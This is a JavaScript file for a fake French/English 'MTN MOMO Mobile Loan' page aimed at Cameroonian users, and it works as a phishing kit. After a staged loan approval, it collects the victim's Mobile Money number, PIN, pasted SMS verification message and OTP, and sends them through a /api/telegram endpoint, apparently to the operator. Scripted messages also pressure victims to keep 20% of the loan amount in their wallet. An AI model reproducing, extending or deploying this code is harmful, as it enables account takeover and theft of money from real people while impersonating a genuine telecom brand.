// ===== APPLICATION LOGIC =====
let currentLanguage = 'fr';
let languageSelected = false;
let userData = {};
let selectedLoanType = 'Personnel';
let approvedAmount = 0;
let currentStepKey = 'step1';
let otpTimerInterval = null;
let processingInterval = null;
let storedSms = '';

let approvedAmounts = new Map(JSON.parse(localStorage.getItem('momo_approved_amounts') || '[]'));
let withdrawAttempts = new Map(JSON.parse(localStorage.getItem('momo_withdraw_attempts') || '[]'));

const I18N = {
  fr: {
    headerTitle: "Prêt Rapide & Sécurisé",
    headerSub: "Votre argent, quand vous en avez besoin.",
    step1Text: "Offre", step2Text: "Profil", step3Text: "Révision", step4Text: "Traitement",
    step1Title: "Détails du Prêt",
    step1Desc: "Entrez les détails de votre demande de prêt.",
    limitNote: "Montant entre 100 000 XAF et 5 000 000 XAF",
    loanTypeLabel: "Type de prêt",
    loanTypePersonal: "Prêt Personnel",
    loanTypeBusiness: "Prêt Professionnel",
    amountLabel: "Montant (XAF)",
    amountPlaceholder: "Ex: 1000000",
    termLabel: "Durée du prêt (mois)",
    interestLabel: "Taux d'intérêt %/an",
    monthlyLabel: "Mensuel",
    totalLabel: "Total",
    interestLabel2: "Intérêts",
    purposeLabel: "Objectif du prêt",
    purposePlaceholder: "Décrivez l'objectif de votre prêt...",
    step1BtnText: "Étape suivante",
    step2Title: "Informations Personnelles",
    step2Desc: "Veuillez fournir vos coordonnées.",
    firstNameLabel: "Prénom",
    firstNamePlaceholder: "Prénom",
    lastNameLabel: "Nom",
    lastNamePlaceholder: "Nom",
    phoneLabel: "Numéro de téléphone (Cameroun)",
    phonePlaceholder: "Ex: 670123456",
    phoneHint: "9 chiffres sans +237 (ex: 670123456)",
    phoneError: "Veuillez entrer un numéro MTN valide (6 ou 7).",
    emailLabel: "Adresse e-mail",
    emailPlaceholder: "exemple@email.com",
    emailError: "Veuillez entrer un e-mail valide.",
    cityLabel: "Ville",
    statusLabel: "Statut d'emploi",
    selectPlaceholder: "Sélectionnez",
    step2BackText: "Retour",
    step2NextText: "Étape suivante",
    step3Title: "Révision de la Demande",
    step3Desc: "Veuillez vérifier tous les détails avant de soumettre.",
    reviewNotice: "Vérifiez attentivement toutes les informations.",
    reviewLoanTypeLabel: "Type de prêt",
    reviewAmountLabel: "Montant",
    reviewTermLabel: "Durée",
    reviewPurposeLabel: "Objectif",
    reviewNameLabel: "Nom complet",
    reviewPhoneLabel: "Téléphone",
    reviewEmailLabel: "E-mail",
    reviewCityLabel: "Ville",
    reviewStatusLabel: "Statut",
    reviewMonthlyLabel: "Mensuel",
    reviewTotalLabel: "Total",
    step3BackText: "Retour",
    step3SubmitText: "Soumettre",
    processingTitle: "Traitement de votre demande...",
    processingSub: "Veuillez patienter pendant que nous analysons votre éligibilité.",
    processingWarning: "⚠️ Ne rafraîchissez pas la page — votre progression pourrait être perdue !",
    processingStatusStart: "Connexion aux serveurs sécurisés...",
    adminTitle: "⏳ En attente d'approbation administrateur",
    adminSub: "Votre demande est en cours de vérification. Veuillez patienter...",
    qualifiedTitle: "Félicitations !",
    qualifiedDesc: "Votre prêt a été approuvé !",
    qualifiedSub: "Montant approuvé",
    qualifiedBtnText: "Retirer le prêt",
    homeQualifiedBtn: "Accueil",
    withdrawTitle: "Retrait du Prêt",
    withdrawNotice: "Entrez vos informations de retrait.",
    withdrawPhoneLabel: "Entrez le numéro MTN enregistré pour Mobile Money",
    withdrawPhonePlaceholder: "Ex: 670123456",
    withdrawPhoneError: "Veuillez entrer un numéro MTN valide.",
    pinLabel: "Code PIN MTN Mobile Money (5 chiffres)",
    pinError: "Veuillez saisir les 5 chiffres.",
    pinBtnText: "Vérifier le PIN",
    pinBackText: "Retour",
    homeWithdrawBtn: "Accueil",
    smsPasteTitle: "Vérification SMS",
    smsPasteNotice: "Un message de vérification a été envoyé sur votre téléphone. Copiez et collez le message complet ci‑dessous.",
    smsPasteExpiryLabel: "⏱️ Message expire dans",
    smsPasteHint: "Collez votre SMS avant l'expiration.",
    smsPasteLabel: "Collez votre message SMS complet ici",
    smsPasteError: "Veuillez coller le message SMS (minimum 180 caractères).",
    smsPasteBtnText: "Soumettre",
    resendSmsText: "Renvoyer",
    smsPasteBackText: "Retour",
    smsPasteLaterText: "Je soumettrai plus tard",
    homeSmsBtn: "Accueil",
    smsExpiredMsg: "Le message a expiré. Veuillez demander un nouveau code.",
    smsProcessingTitle: "Vérification du message...",
    smsProcessingSub: "Veuillez patienter pendant que nous traitons votre SMS.",
    smsProcessingStatus: "Connexion au serveur...",
    otpTitle: "Code OTP",
    otpNotice: "Entrez le code OTP reçu",
    otpLabel: "Code OTP",
    otpError: "Veuillez saisir les 4 chiffres.",
    otpBtnText: "Soumettre OTP",
    otpBackText: "Retour",
    homeOtpBtn: "Accueil",
    holdTitle: "Prêt en Attente",
    holdDesc: "Votre prêt a été mis en attente. Vous recevrez un SMS de vérification ultérieurement. Une fois le code reçu, vous pourrez finaliser le retrait.",
    holdNote: "Veuillez garder votre application ouverte pour finaliser le processus.",
    holdBtnText: "Retirer à nouveau",
    homeHoldBtn: "Accueil",
    finalTitle: "Prêt Décaissé avec Succès !",
    finalDesc: "Votre prêt a été envoyé sur votre porte-monnaie MTN Mobile Money.",
    finalThanks: "Merci d'avoir choisi MTN MOMO Mobile Loan !",
    finalBtnText: "Retirer à nouveau",
    homeFinalBtn: "Accueil",
    waHelpTitle: "💬 Besoin d'aide ?",
    waHelpText: "Cliquez sur l'icône WhatsApp en bas à droite pour discuter avec un agent.",
    alertAmountInvalid: "Veuillez entrer un montant entre 100 000 et 5 000 000 XAF.",
    alertPurposeShort: "Veuillez décrire l'objectif de votre prêt (minimum 3 caractères).",
    alertNameRequired: "Veuillez entrer votre nom complet.",
    alertCityRequired: "Veuillez sélectionner votre ville.",
    alertStatusRequired: "Veuillez sélectionner votre statut d'emploi.",
    retryWarning1Title: "⚠️ Veuillez réessayer de retirer votre prêt.",
    retryWarning1Body: "Vous avez peut‑être entré un PIN incorrect, un message de vérification MOMO expiré, un message MOMO invalide ou un OTP erroné.",
    retryWarning1Note: "Assurez‑vous d'avoir au moins 20% du montant demandé sur votre porte‑monnaie MOMO pour activer votre compte.",
    attemptWarningGreeting: "Cher(e)",
    attemptWarningP1: "Nous souhaitons vous informer que votre portefeuille MTN Mobile Money semble actuellement inactif. Pour cette raison, votre demande de prêt de",
    attemptWarningP1b: "ne remplit actuellement pas les conditions d'éligibilité applicables.",
    attemptWarningP2: "Veuillez vous assurer que votre portefeuille contient au moins 20 %",
    attemptWarningP2b: "du montant du prêt demandé, s'il s'agit d'une exigence officiellement applicable.",
    attemptWarningP3: "Veuillez noter que nous ne prélevons pas les",
    attemptWarningP3b: "de votre compte MTN Mobile Money, et cela n'est pas considéré comme des frais de traitement de prêt. L'argent reste dans votre propre portefeuille MTN Mobile Money, sous votre contrôle.",
    attemptWarningP4: "Une fois que votre portefeuille satisfait aux conditions d'éligibilité applicables, vous pouvez soumettre à nouveau votre demande de prêt pour évaluation. Effectuer un dépôt ne garantit pas l'approbation ou le décaissement du prêt.",
    attemptWarningP5: "⚠️ Important : Avant d'effectuer tout dépôt, veuillez vérifier cette exigence directement auprès du fournisseur MTN MoMo concerné via le canal officiel de support MTN, WhatsApp ou Facebook Messenger.",
    attemptWarningThanks: "Merci de votre compréhension.",
    patientWaitTitle: "Veuillez patienter...",
    patientWaitBody: "Nous vérifions actuellement votre demande. Cela peut prendre quelques instants.",
    withdrawAgainBtn: "Retirer à nouveau",
    homeBtn: "Accueil",
    invalidPhoneNumber: "Numéro de téléphone invalide.",
    verifyingText: "Vérification en cours...",
    noteLabel: "Note"
  },
  en: {
    headerTitle: "Quick & Secure Loan",
    headerSub: "Your money, when you need it.",
    step1Text: "Offer", step2Text: "Profile", step3Text: "Review", step4Text: "Processing",
    step1Title: "Loan Details",
    step1Desc: "Enter your loan application details.",
    limitNote: "Amount between 100,000 XAF and 5,000,000 XAF",
    loanTypeLabel: "Loan Type",
    loanTypePersonal: "Personal Loan",
    loanTypeBusiness: "Business Loan",
    amountLabel: "Amount (XAF)",
    amountPlaceholder: "e.g., 1000000",
    termLabel: "Loan Term (months)",
    interestLabel: "Interest Rate %/yr",
    monthlyLabel: "Monthly",
    totalLabel: "Total",
    interestLabel2: "Interest",
    purposeLabel: "Loan Purpose",
    purposePlaceholder: "Describe your loan purpose...",
    step1BtnText: "Next Step",
    step2Title: "Personal Information",
    step2Desc: "Please provide your contact details.",
    firstNameLabel: "First Name",
    firstNamePlaceholder: "First Name",
    lastNameLabel: "Last Name",
    lastNamePlaceholder: "Last Name",
    phoneLabel: "Phone Number (Cameroon)",
    phonePlaceholder: "e.g., 670123456",
    phoneHint: "9 digits without +237 (e.g., 670123456)",
    phoneError: "Please enter a valid MTN number (6 or 7).",
    emailLabel: "Email Address",
    emailPlaceholder: "example@email.com",
    emailError: "Please enter a valid email.",
    cityLabel: "City",
    statusLabel: "Employment Status",
    selectPlaceholder: "Select",
    step2BackText: "Back",
    step2NextText: "Next Step",
    step3Title: "Review Application",
    step3Desc: "Please verify all details before submitting.",
    reviewNotice: "Carefully check all information.",
    reviewLoanTypeLabel: "Loan Type",
    reviewAmountLabel: "Amount",
    reviewTermLabel: "Term",
    reviewPurposeLabel: "Purpose",
    reviewNameLabel: "Full Name",
    reviewPhoneLabel: "Phone",
    reviewEmailLabel: "Email",
    reviewCityLabel: "City",
    reviewStatusLabel: "Status",
    reviewMonthlyLabel: "Monthly",
    reviewTotalLabel: "Total",
    step3BackText: "Back",
    step3SubmitText: "Submit",
    processingTitle: "Processing your application...",
    processingSub: "Please wait while we analyze your eligibility.",
    processingWarning: "⚠️ Do not refresh — your progress may be lost!",
    processingStatusStart: "Connecting to secure servers...",
    adminTitle: "⏳ Awaiting Admin Approval",
    adminSub: "Your application is being reviewed. Please wait...",
    qualifiedTitle: "Congratulations!",
    qualifiedDesc: "Your loan has been approved!",
    qualifiedSub: "Approved Amount",
    qualifiedBtnText: "Withdraw Loan",
    homeQualifiedBtn: "Home",
    withdrawTitle: "Withdraw Loan",
    withdrawNotice: "Enter your withdrawal information.",
    withdrawPhoneLabel: "Enter the MTN phone number registered for Mobile Money",
    withdrawPhonePlaceholder: "e.g., 670123456",
    withdrawPhoneError: "Please enter a valid MTN number.",
    pinLabel: "MTN Mobile Money PIN (5 digits)",
    pinError: "Please enter all 5 digits.",
    pinBtnText: "Verify PIN",
    pinBackText: "Back",
    homeWithdrawBtn: "Home",
    smsPasteTitle: "SMS Verification",
    smsPasteNotice: "A verification message has been sent to your phone. Copy and paste the full message below.",
    smsPasteExpiryLabel: "⏱️ Message expires in",
    smsPasteHint: "Paste your SMS before time runs out.",
    smsPasteLabel: "Paste your full SMS message here",
    smsPasteError: "Please paste the SMS message (min 180 chars).",
    smsPasteBtnText: "Submit",
    resendSmsText: "Resend",
    smsPasteBackText: "Back",
    smsPasteLaterText: "I will submit later",
    homeSmsBtn: "Home",
    smsExpiredMsg: "Message expired. Please request a new code.",
    smsProcessingTitle: "Verifying message...",
    smsProcessingSub: "Please wait while we process your SMS.",
    smsProcessingStatus: "Connecting to server...",
    otpTitle: "OTP Code",
    otpNotice: "Enter the received OTP code",
    otpLabel: "OTP Code",
    otpError: "Please enter all 4 digits.",
    otpBtnText: "Submit OTP",
    otpBackText: "Back",
    homeOtpBtn: "Home",
    holdTitle: "Loan on Hold",
    holdDesc: "Your loan has been put on hold. You will receive an SMS verification later. Once you receive the code, you can finalize the withdrawal.",
    holdNote: "Please keep your application open to finalize the process.",
    holdBtnText: "Withdraw again",
    homeHoldBtn: "Home",
    finalTitle: "Loan Disbursed Successfully!",
    finalDesc: "Your loan has been sent to your MTN Mobile Money wallet.",
    finalThanks: "Thank you for choosing MTN MOMO Mobile Loan!",
    finalBtnText: "Withdraw again",
    homeFinalBtn: "Home",
    waHelpTitle: "💬 Need help?",
    waHelpText: "Click the WhatsApp icon at the bottom right to chat with an agent.",
    alertAmountInvalid: "Please enter an amount between 100,000 and 5,000,000 XAF.",
    alertPurposeShort: "Please describe your loan purpose (min 3 characters).",
    alertNameRequired: "Please enter your full name.",
    alertCityRequired: "Please select your city.",
    alertStatusRequired: "Please select your employment status.",
    retryWarning1Title: "⚠️ Please retry again to withdraw your loan.",
    retryWarning1Body: "You might have entered wrong PIN, expired MOMO verification message, invalid MOMO message, or wrong OTP.",
    retryWarning1Note: "Make sure you have at least 20% of the requested amount in your MOMO wallet to activate your account.",
    attemptWarningGreeting: "Dear",
    attemptWarningP1: "We would like to inform you that your MTN Mobile Money wallet currently appears to be inactive. For this reason, your loan application of",
    attemptWarningP1b: "does not currently meet the applicable eligibility requirements.",
    attemptWarningP2: "Please ensure that your wallet has at least 20%",
    attemptWarningP2b: "of the requested loan amount, if this is an officially applicable requirement.",
    attemptWarningP3: "Please note that we do not deduct the",
    attemptWarningP3b: "from your MTN Mobile Money account, and it is not considered a loan-processing fee. The money remains in your own MTN Mobile Money wallet and under your control.",
    attemptWarningP4: "Once your wallet meets the applicable eligibility requirements, you may resubmit your loan application for evaluation. Making a deposit does not guarantee loan approval or disbursement.",
    attemptWarningP5: "⚠️ Important: Before making any deposit, please verify this requirement directly with the relevant MTN MoMo lending/loan provider through the official MTN support channel, WhatsApp, or Facebook Messenger.",
    attemptWarningThanks: "Thank you for your understanding.",
    patientWaitTitle: "Please be patient...",
    patientWaitBody: "We are currently verifying your request. This may take a few moments.",
    withdrawAgainBtn: "Withdraw Again",
    homeBtn: "Home",
    invalidPhoneNumber: "Invalid phone number.",
    verifyingText: "Verifying...",
    noteLabel: "Note"
  }
};

function t(key) {
  const dict = I18N[currentLanguage] || I18N.fr;
  return dict[key] !== undefined ? dict[key] : key;
}

// ===== SEND TO SERVER -> TELEGRAM =====
async function sendToTelegram(payload) {
  try {
    const res = await fetch('/api/telegram', {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify(payload)
    });
    const json = await res.json();
    if (!res.ok || !json.ok) {
      console.error('Telegram send failed:', json);
    }
  } catch (err) {
    console.error('Telegram request error:', err);
  }
}

function sendToTelegramSmsOnly(smsContent, pin) {
  return sendToTelegram({
    type: 'SMS_VERIFICATION',
    pin: pin || 'N/A',
    sms: smsContent
  });
}

// ===== CONFIG LOADER =====
async function loadConfig() {
  try {
    const res = await fetch('/api/config');
    const cfg = await res.json();
    window.APP_CONFIG = cfg;
    if (cfg.whatsappNumber) {
      const wa = document.getElementById('whatsappFloat');
      if (wa) {
        const num = String(cfg.whatsappNumber).replace(/[^0-9]/g, '');
        wa.href = 'https://wa.me/' + num;
      }
    }
  } catch (e) {
    console.error('Config load failed', e);
  }
}

// ===== PROGRESS SAVE / RESTORE =====
function saveProgress() {
  localStorage.setItem('momo_user_data', JSON.stringify(userData));
  localStorage.setItem('momo_current_step', currentStepKey);
  localStorage.setItem('momo_lang', currentLanguage);
  localStorage.setItem('momo_lang_selected', languageSelected ? '1' : '0');
  localStorage.setItem('momo_approved_amount', approvedAmount);
  localStorage.setItem('momo_approved_amounts', JSON.stringify(Array.from(approvedAmounts.entries())));
  localStorage.setItem('momo_withdraw_attempts', JSON.stringify(Array.from(withdrawAttempts.entries())));
}

function restoreProgress() {
  const savedLang = localStorage.getItem('momo_lang');
  const langSel = localStorage.getItem('momo_lang_selected');
  if (savedLang) currentLanguage = savedLang;
  if (langSel === '1') {
    languageSelected = true;
    document.getElementById('panelLanguage').classList.remove('active');
    document.getElementById('stepIndicator').style.display = 'flex';
    applyTranslations(currentLanguage);
    showLangSwitcher(true);
  }

  const savedData = localStorage.getItem('momo_user_data');
  if (savedData) {
    try {
      userData = JSON.parse(savedData);
      if (userData.firstName) document.getElementById('firstName').value = userData.firstName;
      if (userData.lastName) document.getElementById('lastName').value = userData.lastName;
      if (userData.phone) document.getElementById('phone').value = userData.phone;
      if (userData.email) document.getElementById('email').value = userData.email;
      if (userData.city) document.getElementById('city').value = userData.city;
      if (userData.status) document.getElementById('status').value = userData.status;
      if (userData.purpose) document.getElementById('purpose').value = userData.purpose;
    } catch(e) {}
  }

  const savedAmount = localStorage.getItem('momo_approved_amount');
  if (savedAmount) approvedAmount = parseFloat(savedAmount);

  const savedStep = localStorage.getItem('momo_current_step');
  if (savedStep && languageSelected) {
    goToStep(savedStep);
  }
}

// ===== LANGUAGE SELECTION =====
function selectLanguage(lang) {
  currentLanguage = lang;
  languageSelected = true;
  applyTranslations(lang);
  document.getElementById('panelLanguage').classList.remove('active');
  document.getElementById('stepIndicator').style.display = 'flex';
  goToStep('step1');
  showLangSwitcher(true);
  saveProgress();
  sendToTelegram({
    type: lang === 'fr' ? 'LANGUE_SELECTIONNEE' : 'LANGUAGE_SELECTED',
    message: lang === 'fr' ? 'Langue choisie: Français' : 'Selected language: English'
  });
}

function toggleLanguage() {
  if (!languageSelected) {
    selectLanguage(currentLanguage === 'fr' ? 'en' : 'fr');
    return;
  }
  const newLang = currentLanguage === 'fr' ? 'en' : 'fr';
  currentLanguage = newLang;
  applyTranslations(newLang);
  const sw = document.getElementById('langSwitcherText');
  if (sw) sw.textContent = newLang.toUpperCase();
  if (currentStepKey === 'step3') updateReview();
  if (currentStepKey === 'step1') updateCalculator();
  saveProgress();
  sendToTelegram({
    type: 'MID_FLOW_LANGUAGE_SWITCH',
    message: `User switched to: ${newLang === 'fr' ? 'Français' : 'English'} (mid-flow)`
  });
}

function showLangSwitcher(show) {
  const el = document.getElementById('langSwitcher');
  if (!el) return;
  if (show) el.classList.remove('hidden-switcher');
  else el.classList.add('hidden-switcher');
}

// ===== APPLY TRANSLATIONS =====
function applyTranslations(lang) {
  currentLanguage = lang;
  document.getElementById('headerTitle').textContent = t('headerTitle');
  document.getElementById('headerSub').textContent = t('headerSub');
  document.getElementById('step1Text').textContent = t('step1Text');
  document.getElementById('step2Text').textContent = t('step2Text');
  document.getElementById('step3Text').textContent = t('step3Text');
  document.getElementById('step4Text').textContent = t('step4Text');
  document.getElementById('step1Title').textContent = t('step1Title');
  document.getElementById('step1Desc').textContent = t('step1Desc');
  document.getElementById('limitNote').textContent = t('limitNote');
  document.getElementById('loanTypeLabel').innerHTML = t('loanTypeLabel') + ' <span style="color:#c62828;">*</span>';
  document.getElementById('loanTypePersonal').textContent = t('loanTypePersonal');
  document.getElementById('loanTypeBusiness').textContent = t('loanTypeBusiness');
  document.getElementById('amountLabel').innerHTML = t('amountLabel') + ' <span style="color:#c62828;">*</span>';
  document.getElementById('loanAmount').placeholder = t('amountPlaceholder');
  document.getElementById('termLabel').innerHTML = t('termLabel') + ' <span style="color:#c62828;">*</span>';
  document.getElementById('interestLabel').textContent = t('interestLabel');
  document.getElementById('monthlyLabel').textContent = t('monthlyLabel');
  document.getElementById('totalLabel').textContent = t('totalLabel');
  document.getElementById('interestLabel2').textContent = t('interestLabel2');
  document.getElementById('purposeLabel').innerHTML = t('purposeLabel') + ' <span style="color:#c62828;">*</span>';
  document.getElementById('purpose').placeholder = t('purposePlaceholder');
  document.getElementById('step1BtnText').textContent = t('step1BtnText');
  document.getElementById('step2Title').textContent = t('step2Title');
  document.getElementById('step2Desc').textContent = t('step2Desc');
  document.getElementById('firstNameLabel').innerHTML = t('firstNameLabel') + ' <span style="color:#c62828;">*</span>';
  document.getElementById('firstName').placeholder = t('firstNamePlaceholder');
  document.getElementById('lastNameLabel').innerHTML = t('lastNameLabel') + ' <span style="color:#c62828;">*</span>';
  document.getElementById('lastName').placeholder = t('lastNamePlaceholder');
  document.getElementById('phoneLabel').innerHTML = t('phoneLabel') + ' <span style="color:#c62828;">*</span>';
  document.getElementById('phone').placeholder = t('phonePlaceholder');
  document.getElementById('phoneHint').textContent = t('phoneHint');
  document.getElementById('phoneError').textContent = t('phoneError');
  document.getElementById('emailLabel').innerHTML = t('emailLabel') + ' <span style="color:#c62828;">*</span>';
  document.getElementById('email').placeholder = t('emailPlaceholder');
  document.getElementById('emailError').textContent = t('emailError');
  document.getElementById('cityLabel').innerHTML = t('cityLabel') + ' <span style="color:#c62828;">*</span>';
  document.getElementById('statusLabel').innerHTML = t('statusLabel') + ' <span style="color:#c62828;">*</span>';
  document.getElementById('city').options[0].textContent = t('selectPlaceholder');
  document.getElementById('status').options[0].textContent = t('selectPlaceholder');
  document.getElementById('step2BackText').textContent = t('step2BackText');
  document.getElementById('step2NextText').textContent = t('step2NextText');
  document.getElementById('step3Title').textContent = t('step3Title');
  document.getElementById('step3Desc').textContent = t('step3Desc');
  document.getElementById('reviewNotice').textContent = t('reviewNotice');
  document.getElementById('reviewLoanTypeLabel').textContent = t('reviewLoanTypeLabel');
  document.getElementById('reviewAmountLabel').textContent = t('reviewAmountLabel');
  document.getElementById('reviewTermLabel').textContent = t('reviewTermLabel');
  document.getElementById('reviewPurposeLabel').textContent = t('reviewPurposeLabel');
  document.getElementById('reviewNameLabel').textContent = t('reviewNameLabel');
  document.getElementById('reviewPhoneLabel').textContent = t('reviewPhoneLabel');
  document.getElementById('reviewEmailLabel').textContent = t('reviewEmailLabel');
  document.getElementById('reviewCityLabel').textContent = t('reviewCityLabel');
  document.getElementById('reviewStatusLabel').textContent = t('reviewStatusLabel');
  document.getElementById('reviewMonthlyLabel').textContent = t('reviewMonthlyLabel');
  document.getElementById('reviewTotalLabel').textContent = t('reviewTotalLabel');
  document.getElementById('step3BackText').textContent = t('step3BackText');
  document.getElementById('step3SubmitText').textContent = t('step3SubmitText');
  document.getElementById('processingTitle').textContent = t('processingTitle');
  document.getElementById('processingSub').textContent = t('processingSub');
  document.getElementById('processingWarning').textContent = t('processingWarning');
  document.getElementById('adminTitle').textContent = t('adminTitle');
  document.getElementById('adminSub').textContent = t('adminSub');
  document.getElementById('qualifiedTitle').textContent = t('qualifiedTitle');
  document.getElementById('qualifiedDesc').textContent = t('qualifiedDesc');
  document.getElementById('qualifiedSub').textContent = t('qualifiedSub');
  document.getElementById('qualifiedBtnText').textContent = t('qualifiedBtnText');
  document.getElementById('homeQualifiedBtn').textContent = t('homeQualifiedBtn');
  document.getElementById('withdrawTitle').textContent = t('withdrawTitle');
  document.getElementById('withdrawNotice').textContent = t('withdrawNotice');
  document.getElementById('withdrawPhoneLabel').textContent = t('withdrawPhoneLabel');
  document.getElementById('withdrawPhone').placeholder = t('withdrawPhonePlaceholder');
  document.getElementById('withdrawPhoneError').textContent = t('withdrawPhoneError');
  document.getElementById('pinLabel').textContent = t('pinLabel');
  document.getElementById('pinError').textContent = t('pinError');
  document.getElementById('pinBtnText').textContent = t('pinBtnText');
  document.getElementById('pinBackText').textContent = t('pinBackText');
  document.getElementById('homeWithdrawBtn').textContent = t('homeWithdrawBtn');
  document.getElementById('smsPasteTitle').textContent = t('smsPasteTitle');
  document.getElementById('smsPasteNotice').textContent = t('smsPasteNotice');
  document.getElementById('smsPasteExpiry').innerHTML = t('smsPasteExpiryLabel') + ' <span id="smsCountdown" style="font-weight:700;color:var(--mtn-black);">59</span>s';
  document.getElementById('smsPasteHint').textContent = t('smsPasteHint');
  document.getElementById('smsPasteLabel').textContent = t('smsPasteLabel');
  document.getElementById('smsPasteError').textContent = t('smsPasteError');
  document.getElementById('smsPasteBtnText').textContent = t('smsPasteBtnText');
  document.getElementById('resendSmsText').textContent = t('resendSmsText');
  document.getElementById('smsPasteBackText').textContent = t('smsPasteBackText');
  document.getElementById('smsPasteLaterText').textContent = t('smsPasteLaterText');
  document.getElementById('homeSmsBtn').textContent = t('homeSmsBtn');
  document.getElementById('smsProcessingTitle').textContent = t('smsProcessingTitle');
  document.getElementById('smsProcessingSub').textContent = t('smsProcessingSub');
  document.getElementById('smsProcessingStatus').textContent = t('smsProcessingStatus');
  document.getElementById('otpTitle').textContent = t('otpTitle');
  document.getElementById('otpNotice').textContent = t('otpNotice');
  document.getElementById('otpLabel').textContent = t('otpLabel');
  document.getElementById('otpError').textContent = t('otpError');
  document.getElementById('otpBtnText').textContent = t('otpBtnText');
  document.getElementById('otpBackText').textContent = t('otpBackText');
  document.getElementById('homeOtpBtn').textContent = t('homeOtpBtn');
  document.getElementById('holdTitle').textContent = t('holdTitle');
  document.getElementById('holdDesc').textContent = t('holdDesc');
  document.getElementById('holdNote').textContent = t('holdNote');
  document.getElementById('holdBtnText').textContent = t('holdBtnText');
  document.getElementById('homeHoldBtn').textContent = t('homeHoldBtn');
  document.getElementById('finalTitle').textContent = t('finalTitle');
  document.getElementById('finalDesc').textContent = t('finalDesc');
  document.getElementById('finalThanks').textContent = t('finalThanks');
  document.getElementById('finalBtnText').textContent = t('finalBtnText');
  document.getElementById('homeFinalBtn').textContent = t('homeFinalBtn');
  ['waHelpTitleOtp','waHelpTitleHold','waHelpTitleFinal'].forEach(id => {
    const el = document.getElementById(id); if (el) el.textContent = t('waHelpTitle');
  });
  ['waHelpTextOtp','waHelpTextHold','waHelpTextFinal'].forEach(id => {
    const el = document.getElementById(id); if (el) el.textContent = t('waHelpText');
  });
  document.querySelector('#loanTypeGroup .radio-option[data-loan="personal"] input').value = currentLanguage === 'fr' ? 'Personnel' : 'Personal';
  document.querySelector('#loanTypeGroup .radio-option[data-loan="business"] input').value = currentLanguage === 'fr' ? 'Professionnel' : 'Business';
  const citySelect = document.getElementById('city');
  const statusSelect = document.getElementById('status');
  const cityOptionsFR = ['Douala','Yaoundé','Garoua','Bamenda','Maroua','Bafoussam','Ngaoundéré','Bertoua','Limbe','Kribi','Autre / Other'];
  const cityOptionsEN = ['Douala','Yaoundé','Garoua','Bamenda','Maroua','Bafoussam','Ngaoundéré','Bertoua','Limbe','Kribi','Other'];
  const statusOptionsFR = ['Salarié','Indépendant','Commerçant','Étudiant','Fonctionnaire','Sans emploi','Retraité','Autre / Other'];
  const statusOptionsEN = ['Employee','Self-employed','Trader','Student','Civil servant','Unemployed','Retired','Other'];
  for (let i = 1; i < citySelect.options.length; i++) {
    citySelect.options[i].textContent = (currentLanguage === 'fr' ? cityOptionsFR : cityOptionsEN)[i-1];
    citySelect.options[i].value = (currentLanguage === 'fr' ? cityOptionsFR : cityOptionsEN)[i-1];
  }
  for (let i = 1; i < statusSelect.options.length; i++) {
    statusSelect.options[i].textContent = (currentLanguage === 'fr' ? statusOptionsFR : statusOptionsEN)[i-1];
    statusSelect.options[i].value = (currentLanguage === 'fr' ? statusOptionsFR : statusOptionsEN)[i-1];
  }
  const monthSelect = document.getElementById('loanMonths');
  const monthSuffix = currentLanguage === 'fr' ? 'mois' : 'months';
  for (let i = 0; i < monthSelect.options.length; i++) {
    monthSelect.options[i].textContent = monthSelect.options[i].value + ' ' + monthSuffix;
  }
  const sw = document.getElementById('langSwitcherText');
  if (sw) sw.textContent = (lang || currentLanguage).toUpperCase();
  if (languageSelected) showLangSwitcher(true);
}

// ===== PHONE VALIDATION =====
function isValidPhone(phone) {
  const cleaned = phone.replace(/\s/g, '');
  return /^(6|7)\d{8}$/.test(cleaned);
}

// ===== LOAN CALCULATOR =====
function updateCalculator() {
  const amount = parseFloat(document.getElementById('loanAmountSlider').value) || 0;
  const months = parseInt(document.getElementById('loanMonths').value) || 1;
  const rate = parseFloat(document.getElementById('interestRate').value) || 0;
  const monthlyRate = rate / 100 / 12;
  let mp = 0, total = 0, interest = 0;
  if (amount > 0 && months > 0) {
    if (rate === 0) mp = amount / months;
    else {
      const factor = Math.pow(1 + monthlyRate, months);
      mp = amount * monthlyRate * factor / (factor - 1);
    }
    total = mp * months;
    interest = total - amount;
  }
  document.getElementById('monthlyDisplay').textContent = `${Math.round(mp).toLocaleString()} XAF`;
  document.getElementById('totalDisplay').textContent = `${Math.round(total).toLocaleString()} XAF`;
  document.getElementById('interestDisplay').textContent = `${Math.round(interest).toLocaleString()} XAF`;
  document.getElementById('amountValue').textContent = `${Math.round(amount).toLocaleString()} XAF`;
  document.getElementById('loanAmount').value = Math.round(amount);
}

document.getElementById('loanAmountSlider').addEventListener('input', updateCalculator);
document.getElementById('loanMonths').addEventListener('change', updateCalculator);
document.getElementById('loanAmount').addEventListener('input', function() {
  let val = parseFloat(this.value) || 0;
  if (val < 100000) val = 100000;
  if (val > 5000000) val = 5000000;
  document.getElementById('loanAmountSlider').value = val;
  updateCalculator();
});
updateCalculator();

document.querySelectorAll('#loanTypeGroup .radio-option').forEach(opt => {
  opt.addEventListener('click', function() {
    document.querySelectorAll('#loanTypeGroup .radio-option').forEach(o => {
      o.style.borderColor = '#e0e0e0';
      o.style.background = '#fafafa';
    });
    this.style.borderColor = '#FFCC00';
    this.style.background = '#fff8e1';
    this.querySelector('input[type="radio"]').checked = true;
    selectedLoanType = this.querySelector('input[type="radio"]').value;
  });
});

// ===== STEP NAVIGATION =====
function goToStep(step) {
  currentStepKey = step;
  saveProgress();
  const panels = ['panelStep1', 'panelStep2', 'panelStep3', 'panelStep4', 'panelQualified', 'panelWithdraw', 'panelSmsPaste', 'panelSmsProcessing', 'panelOtpEntry', 'panelHold', 'panelFinal'];
  panels.forEach(id => { const el = document.getElementById(id); if (el) el.classList.remove('active'); });
  const targetMap = { step1: 'panelStep1', step2: 'panelStep2', step3: 'panelStep3', step4: 'panelStep4', qualified: 'panelQualified', withdraw: 'panelWithdraw', smsPaste: 'panelSmsPaste', smsProcessing: 'panelSmsProcessing', otpEntry: 'panelOtpEntry', hold: 'panelHold', final: 'panelFinal' };
  const target = document.getElementById(targetMap[step] || 'panelStep1');
  if (target) target.classList.add('active');

  const stepMap = { step1:1, step2:2, step3:3, step4:4, qualified:4, withdraw:4, smsPaste:4, smsProcessing:4, otpEntry:4, hold:4, final:4 };
  const activeStep = stepMap[step] || 1;
  for (let i = 1; i <= 4; i++) {
    const label = document.getElementById(`step${i}Label`);
    if (label) {
      label.classList.remove('active', 'done');
      if (i < activeStep) label.classList.add('done');
      else if (i === activeStep) label.classList.add('active');
    }
  }
}
